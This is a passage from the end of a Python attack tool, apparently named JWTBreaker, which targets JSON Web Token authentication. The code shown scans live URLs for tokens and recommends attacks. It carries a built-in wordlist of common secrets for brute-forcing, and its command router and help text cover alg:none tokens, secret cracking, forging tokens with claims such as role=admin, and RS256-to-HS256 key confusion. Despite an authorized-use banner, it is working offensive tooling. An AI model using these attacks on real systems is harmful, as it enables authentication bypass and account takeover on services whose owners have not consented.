                    print(f"       Download public key for confusion attack!")
            except Exception:
                pass

    except HTTPError as e:
        print(yellow(f"  [*] HTTP {e.code} — server responded (checking headers/body)"))
        for hname, hval in e.headers.items():
            if any(k in hname.lower() for k in ["auth", "token", "jwt"]):
                found_tokens.append({"location": f"Error Header: {hname}", "token": hval})
    except Exception as e:
        print(red(f"  [!] Could not reach target: {e}\n"))
        return

    # Remove duplicate tokens
    seen   = set()
    unique = []
    for t in found_tokens:
        if t["token"] not in seen:
            seen.add(t["token"])
            unique.append(t)
    found_tokens = unique

    if not found_tokens:
        print(yellow("\n  [-] No JWT tokens found at this URL"))
        print(dim("      Tip: Try authenticated endpoints (login first, then scan)"))
        print(dim("      Or check the browser DevTools → Application → Cookies\n"))
        return

    print(green(f"\n  [+] Found {len(found_tokens)} JWT token(s)!\n"))

    for idx, item in enumerate(found_tokens, 1):
        print(bold(f"  ── Token #{idx}  [{item['location']}] " + "─" * 30))
        print(f"  {dim(item['token'][:80])}...\n")

        jwt = parse_jwt(item["token"])
        if not jwt:
            continue

        alg = jwt["header"].get("alg", "?")
        print(f"  Algorithm : {green(alg)}")
        print(f"  Payload   : {json.dumps(jwt['payload'])}")

        findings = analyze_claims(jwt["payload"])
        for severity, message, color in findings:
            c_func = {"RED": red, "YELLOW": yellow, "GREEN": green, "BLUE": blue}.get(color, str)
            print(f"  {c_func('['+severity+']'):<22} {message}")

        print(bold("\n  Recommended attacks:"))
        if alg.lower().startswith("hs"):
            print(f"  → {yellow('crack:')}  python3 jwt_attacker.py crack \"{item['token'][:40]}...\" rockyou.txt")
        if alg.lower().startswith("rs") or alg.lower().startswith("es"):
            print(f"  → {yellow('confuse:')} python3 jwt_attacker.py confuse \"{item['token'][:30]}...\" pubkey.pem")
        print(f"  → {yellow('none:')}   python3 jwt_attacker.py none \"{item['token'][:40]}...\"")
        print()


# ══════════════════════════════════════════════════════════════════════════════
#  BUILT-IN WORDLIST — used when no wordlist is provided
# ══════════════════════════════════════════════════════════════════════════════

BUILTIN_WORDLIST = [
    # Most common JWT secrets found in the wild
    "secret", "Secret", "SECRET",
    "password", "Password", "PASSWORD",
    "password123", "Password123",
    "jwt_secret", "jwt-secret", "JWT_SECRET",
    "your-256-bit-secret", "your-secret-key",
    "supersecret", "super_secret", "SuperSecret",
    "changeme", "change_me", "ChangeMe",
    "1234567890", "0987654321", "123456",
    "qwerty", "letmein", "welcome",
    "admin", "administrator", "root",
    "test", "testing", "development",
    "production", "staging", "dev",
    "app_secret", "app-secret", "application_secret",
    "auth_secret", "auth-secret",
    "token_secret", "token-secret",
    "session_secret", "session-secret",
    "key", "secretkey", "secret_key", "secretKey",
    "mysecret", "my_secret", "my-secret",
    "jwttoken", "jwt_token", "jwt-token",
    "HS256", "RS256", "HS512",
    "abcdefghijklmnopqrstuvwxyz",
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "qwertyuiopasdfghjklzxcvbnm",
    "thisisasecret", "this_is_a_secret",
    "shhh", "private", "confidential",
    "flask", "django", "rails", "laravel",
    "express", "node", "spring",
]


# ══════════════════════════════════════════════════════════════════════════════
#  MAIN — Argument Parser & Command Router
# ══════════════════════════════════════════════════════════════════════════════

BANNER = f"""
{C.BLUE}{C.BOLD}
  ╔══════════════════════════════════════════════════════════════════╗
  ║              JWTBreaker — JWT Security Testing Toolkit           ║
  ║  For authorized bug bounty hunting and penetration testing only  ║
  ╚══════════════════════════════════════════════════════════════════╝
{C.RESET}"""

HELP = f"""
  {bold('COMMANDS:')}

  {cyan('decode')}   <token>
    Decode and analyze a JWT. Checks expiry, algorithm, privilege claims.

  {cyan('none')}     <token>
    Generate alg:none attack tokens (6 variants + escalated payloads).

  {cyan('crack')}    <token> <wordlist>
    Brute-force the HMAC secret. Use rockyou.txt or common-jwt-secrets.txt.
    If no wordlist given, tries {len(BUILTIN_WORDLIST)} built-in common secrets.

  {cyan('forge')}    <token> <secret> [claim=value ...]
    Forge a new signed JWT. Use after finding secret via crack.
    Example: forge <token> mysecret role=admin exp=9999999999

  {cyan('confuse')}  <token> <pubkey.pem>
    RS256→HS256 algorithm confusion attack. Needs the server's public key.
    Find it at: /.well-known/jwks.json or /api/auth/certs

  {cyan('scan')}     <url>
    Scan a live URL for JWT tokens in cookies, headers, and JSON body.

  {bold('EXAMPLES:')}
    python3 jwt_attacker.py decode  eyJhbGciOiJIUzI1NiJ9...
    python3 jwt_attacker.py none    eyJhbGciOiJIUzI1NiJ9...
    python3 jwt_attacker.py crack   eyJhbGci... rockyou.txt
    python3 jwt_attacker.py forge   eyJhbGci... secret role=admin
    python3 jwt_attacker.py confuse eyJhbGci... pubkey.pem
    python3 jwt_attacker.py scan    https://example.com/api/profile
"""

import re   # needed in scan function — importing here avoids circular issues

def main():
    print(BANNER)

    if len(sys.argv) < 2 or sys.argv[1] in ["-h", "--help", "help"]:
        print(HELP)
        sys.exit(0)

    cmd = sys.argv[1].lower()

    if cmd == "decode":
        if len(sys.argv) < 3:
            print(red("[!] Usage: decode <token>\n"))
            sys.exit(1)
        cmd_decode(sys.argv[2])

    elif cmd == "none":
        if len(sys.argv) < 3:
            print(red("[!] Usage: none <token>\n"))
            sys.exit(1)
        cmd_none_attack(sys.argv[2])

    elif cmd == "crack":
        if len(sys.argv) < 3:
            print(red("[!] Usage: crack <token> [wordlist.txt]\n"))
            sys.exit(1)
        token = sys.argv[2]

        if len(sys.argv) >= 4:
            # Use provided wordlist
            cmd_crack(token, sys.argv[3])
        else:
            # Use built-in wordlist
            print(yellow(f"  [*] No wordlist provided — trying {len(BUILTIN_WORDLIST)} built-in common secrets..."))
            tmp_path = f"/tmp/_jwt_builtin_{int(time.time())}.txt"
            with open(tmp_path, "w") as f:
                f.write("\n".join(BUILTIN_WORDLIST))
            cmd_crack(token, tmp_path)
            os.remove(tmp_path)

    elif cmd == "forge":
        if len(sys.argv) < 4:
            print(red("[!] Usage: forge <token> <secret> [claim=value ...]\n"))
            sys.exit(1)
        token   = sys.argv[2]
        secret  = sys.argv[3]
        overrides = sys.argv[4:] if len(sys.argv) > 4 else []
        cmd_forge(token, secret, overrides)

    elif cmd == "confuse":
        if len(sys.argv) < 4:
            print(red("[!] Usage: confuse <token> <pubkey.pem>\n"))
            sys.exit(1)
        cmd_confuse(sys.argv[2], sys.argv[3])

    elif cmd == "scan":
        if len(sys.argv) < 3:
            print(red("[!] Usage: scan <url>\n"))
            sys.exit(1)
        cmd_scan(sys.argv[2])

    else:
        print(red(f"[!] Unknown command: {cmd}"))
        print(HELP)
        sys.exit(1)


if __name__ == "__main__":
    main()
